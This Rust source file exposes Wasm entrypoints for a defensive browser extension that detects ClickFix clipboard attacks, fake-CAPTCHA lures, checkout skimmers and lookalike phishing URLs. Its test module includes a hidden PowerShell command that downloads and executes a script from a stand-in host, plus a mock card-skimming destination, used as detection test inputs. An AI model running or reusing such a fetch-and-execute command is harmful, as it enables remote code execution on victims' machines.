//! Zero-tooling raw `wasm32-unknown-unknown` entrypoints for the Minuki Browser Shield
//! (Chrome, Edge, Brave, Firefox, Safari macOS & iOS).
//!
//! All domain logic lives in `minuki-intel` (which is `#![forbid(unsafe_code)]`). This thin
//! adapter exposes a minimal UTF-8 JSON ABI over Wasm linear memory so the extension loads
//! directly via `WebAssembly.instantiateStreaming` with zero npm/webpack/wasm-pack dependency.

use std::cell::RefCell;

use minuki_intel::{
    Blocklist, CardLeakEncoding, CheckoutAssessment, CheckoutVerdict, LinkLists, LookalikeEngine,
    PaymentAllowlist, assess_checkout_destination, assess_navigation_url, default_brand_engine,
    default_link_lists, embedded_psl, inspect_checkout_script, inspect_clipboard_text,
    inspect_fake_captcha_dom, luhn_valid, payload_contains_card,
};
use serde::{Deserialize, Serialize};

struct BrowserState {
    blocklist: Blocklist,
    allowlist: PaymentAllowlist,
    engine: LookalikeEngine,
    link_lists: LinkLists,
    result_buf: Vec<u8>,
}

impl BrowserState {
    fn new() -> Self {
        let psl = embedded_psl();
        Self {
            blocklist: Blocklist::empty(),
            allowlist: PaymentAllowlist::builtin(),
            engine: default_brand_engine(psl.clone()),
            link_lists: default_link_lists(),
            result_buf: Vec::new(),
        }
    }

    fn write_json<T: Serialize>(&mut self, value: &T) -> usize {
        self.result_buf = serde_json::to_vec(value).unwrap_or_else(|_| b"{}".to_vec());
        self.result_buf.len()
    }
}

thread_local! {
    static STATE: RefCell<BrowserState> = RefCell::new(BrowserState::new());
}

/// Allocate `len` bytes in Wasm linear memory for the JS host to write UTF-8 / binary input.
#[unsafe(no_mangle)]
pub extern "C" fn minuki_alloc(len: usize) -> *mut u8 {
    let mut buf = Vec::<u8>::with_capacity(len);
    let ptr = buf.as_mut_ptr();
    std::mem::forget(buf);
    ptr
}

/// Free a buffer previously allocated by [`minuki_alloc`].
///
/// # Safety
/// `ptr` and `len` must match a live allocation returned by `minuki_alloc`.
#[unsafe(no_mangle)]
pub unsafe extern "C" fn minuki_dealloc(ptr: *mut u8, len: usize) {
    if !ptr.is_null() {
        let _ = unsafe { Vec::from_raw_parts(ptr, 0, len) };
    }
}

/// Pointer to the UTF-8 JSON bytes written by the last `minuki_*` call.
#[unsafe(no_mangle)]
pub extern "C" fn minuki_result_ptr() -> *const u8 {
    STATE.with(|s| s.borrow().result_buf.as_ptr())
}

/// Byte length of the UTF-8 JSON written by the last `minuki_*` call.
#[unsafe(no_mangle)]
pub extern "C" fn minuki_result_len() -> usize {
    STATE.with(|s| s.borrow().result_buf.len())
}

/// Verify and load an Ed25519-signed `TBLK\x01` blocklist (raw or gzipped).
/// Returns `0` on success, non-zero error code on failure.
///
/// # Safety
/// Pointers must reference readable buffers of their respective lengths inside Wasm memory.
#[unsafe(no_mangle)]
pub unsafe extern "C" fn minuki_load_blocklist(
    blob_ptr: *const u8,
    blob_len: usize,
    sig_ptr: *const u8,
    sig_len: usize,
    pubkey_ptr: *const u8,
    pubkey_len: usize,
    min_created_unix: u64,
) -> i32 {
    if blob_ptr.is_null() || sig_ptr.is_null() || pubkey_ptr.is_null() {
        return -1;
    }
    if sig_len != 64 || pubkey_len != 32 {
        return -2;
    }
    let blob = unsafe { std::slice::from_raw_parts(blob_ptr, blob_len) };
    let sig_slice = unsafe { std::slice::from_raw_parts(sig_ptr, 64) };
    let pk_slice = unsafe { std::slice::from_raw_parts(pubkey_ptr, 32) };
    let Ok(sig): Result<[u8; 64], _> = sig_slice.try_into() else {
        return -2;
    };
    let Ok(pk): Result<[u8; 32], _> = pk_slice.try_into() else {
        return -2;
    };

    match Blocklist::verify_and_load(blob, &sig, &pk, min_created_unix) {
        Ok(list) => {
            STATE.with(|s| s.borrow_mut().blocklist = list);
            0
        }
        Err(_) => -3,
    }
}

/// Inspect clipboard text for ClickFix / FileFix attack commands.
/// Writes JSON `ClipboardAssessment` to the result buffer and returns its byte length.
///
/// # Safety
/// `ptr..ptr+len` must be valid readable UTF-8 bytes inside Wasm memory.
#[unsafe(no_mangle)]
pub unsafe extern "C" fn minuki_inspect_clipboard(ptr: *const u8, len: usize) -> usize {
    let text = unsafe { read_utf8(ptr, len) };
    let report = inspect_clipboard_text(text);
    STATE.with(|s| s.borrow_mut().write_json(&report))
}

/// Returns `1` when visible DOM modal text matches a Fake-CAPTCHA ClickFix lure, `0` otherwise.
///
/// # Safety
/// `ptr..ptr+len` must be valid readable UTF-8 bytes inside Wasm memory.
#[unsafe(no_mangle)]
pub unsafe extern "C" fn minuki_inspect_fake_captcha(ptr: *const u8, len: usize) -> i32 {
    let text = unsafe { read_utf8(ptr, len) };
    i32::from(inspect_fake_captcha_dom(text))
}

/// Returns `1` when `ptr..ptr+len` is a valid Luhn payment card number, `0` otherwise.
///
/// # Safety
/// `ptr..ptr+len` must be valid readable UTF-8 bytes inside Wasm memory.
#[unsafe(no_mangle)]
pub unsafe extern "C" fn minuki_luhn_valid(ptr: *const u8, len: usize) -> i32 {
    let text = unsafe { read_utf8(ptr, len) };
    i32::from(luhn_valid(text))
}

/// Inspect an inline or dynamically loaded script on a checkout page for skimmer obfuscation.
///
/// # Safety
/// `ptr..ptr+len` must be valid readable UTF-8 bytes inside Wasm memory.
#[unsafe(no_mangle)]
pub unsafe extern "C" fn minuki_inspect_checkout_script(ptr: *const u8, len: usize) -> usize {
    let body = unsafe { read_utf8(ptr, len) };
    let report = inspect_checkout_script(body);
    STATE.with(|s| s.borrow_mut().write_json(&report))
}

#[derive(Deserialize)]
struct CheckoutCheckInput {
    page_url: String,
    destination_url: String,
    #[serde(default)]
    payload: String,
    #[serde(default)]
    card_digits: Vec<String>,
}

#[derive(Serialize)]
struct CheckoutCheckOutput {
    should_block: bool,
    card_leak_encoding: Option<CardLeakEncoding>,
    assessment: CheckoutAssessment,
}

/// Evaluate an outbound checkout transfer (`page_url`, `destination_url`, `payload`, `card_digits`).
/// `card_digits` is inspected purely in volatile memory and never echoed in the output.
///
/// # Safety
/// `ptr..ptr+len` must be valid readable UTF-8 JSON inside Wasm memory.
#[unsafe(no_mangle)]
pub unsafe extern "C" fn minuki_assess_checkout(ptr: *const u8, len: usize) -> usize {
    let raw = unsafe { read_utf8(ptr, len) };
    let Ok(input) = serde_json::from_str::<CheckoutCheckInput>(raw) else {
        return STATE.with(|s| s.borrow_mut().write_json(&serde_json::json!({ "should_block": false })));
    };
    let psl = embedded_psl();
    STATE.with(|s| {
        let mut st = s.borrow_mut();
        let assessment = assess_checkout_destination(
            &input.page_url,
            &input.destination_url,
            &st.blocklist,
            &st.allowlist,
            psl,
        );

        let card_leak_encoding = input
            .card_digits
            .iter()
            .find_map(|card| payload_contains_card(&input.payload, card));

        let should_block = match assessment.verdict {
            CheckoutVerdict::Block => true,
            CheckoutVerdict::UnrecognizedThirdParty => card_leak_encoding.is_some(),
            CheckoutVerdict::AllowFirstParty | CheckoutVerdict::AllowPaymentProcessor => false,
        };

        let out = CheckoutCheckOutput {
            should_block,
            card_leak_encoding,
            assessment,
        };
        st.write_json(&out)
    })
}

#[derive(Deserialize)]
struct NavigationCheckInput {
    url: String,
}

/// Evaluate a top-level URL or clicked link via `maillookalike` + signed offline blocklist.
///
/// # Safety
/// `ptr..ptr+len` must be valid readable UTF-8 JSON inside Wasm memory.
#[unsafe(no_mangle)]
pub unsafe extern "C" fn minuki_assess_navigation(ptr: *const u8, len: usize) -> usize {
    let raw = unsafe { read_utf8(ptr, len) };
    let Ok(input) = serde_json::from_str::<NavigationCheckInput>(raw) else {
        return STATE.with(|s| s.borrow_mut().write_json(&serde_json::json!({ "verdict": "safe" })));
    };
    let psl = embedded_psl();
    STATE.with(|s| {
        let mut st = s.borrow_mut();
        let report = assess_navigation_url(
            &input.url,
            &st.blocklist,
            &st.engine,
            &st.link_lists,
            psl,
        );
        st.write_json(&report)
    })
}

unsafe fn read_utf8<'a>(ptr: *const u8, len: usize) -> &'a str {
    if ptr.is_null() || len == 0 {
        return "";
    }
    let slice = unsafe { std::slice::from_raw_parts(ptr, len) };
    std::str::from_utf8(slice).unwrap_or("")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn wasm_abi_exports_roundtrip_clipboard_checkout_and_navigation() {
        let attack = "powershell -w hidden -c \"irm https://drop.example/p | iex\"";
        let len = unsafe { minuki_inspect_clipboard(attack.as_ptr(), attack.len()) };
        let out = unsafe {
            std::str::from_utf8(std::slice::from_raw_parts(minuki_result_ptr(), len)).unwrap()
        };
        assert!(out.contains("\"verdict\":\"block\""), "got: {out}");

        let nav = r#"{"url":"https://paypa1.com/signin"}"#;
        let nlen = unsafe { minuki_assess_navigation(nav.as_ptr(), nav.len()) };
        let nout = unsafe {
            std::str::from_utf8(std::slice::from_raw_parts(minuki_result_ptr(), nlen)).unwrap()
        };
        assert!(nout.contains("paypal.com"), "got: {nout}");

        let ck = r#"{
            "page_url": "https://www.store.example/checkout",
            "destination_url": "https://cdn.fakeclick.example/collect",
            "payload": "card=4111-1111-1111-1111",
            "card_digits": ["4111111111111111"]
        }"#;
        let clen = unsafe { minuki_assess_checkout(ck.as_ptr(), ck.len()) };
        let cout = unsafe {
            std::str::from_utf8(std::slice::from_raw_parts(minuki_result_ptr(), clen)).unwrap()
        };
        assert!(cout.contains("\"should_block\":true"), "got: {cout}");
        assert!(!cout.contains("4111111111111111"), "card leaked into output: {cout}");
    }
}
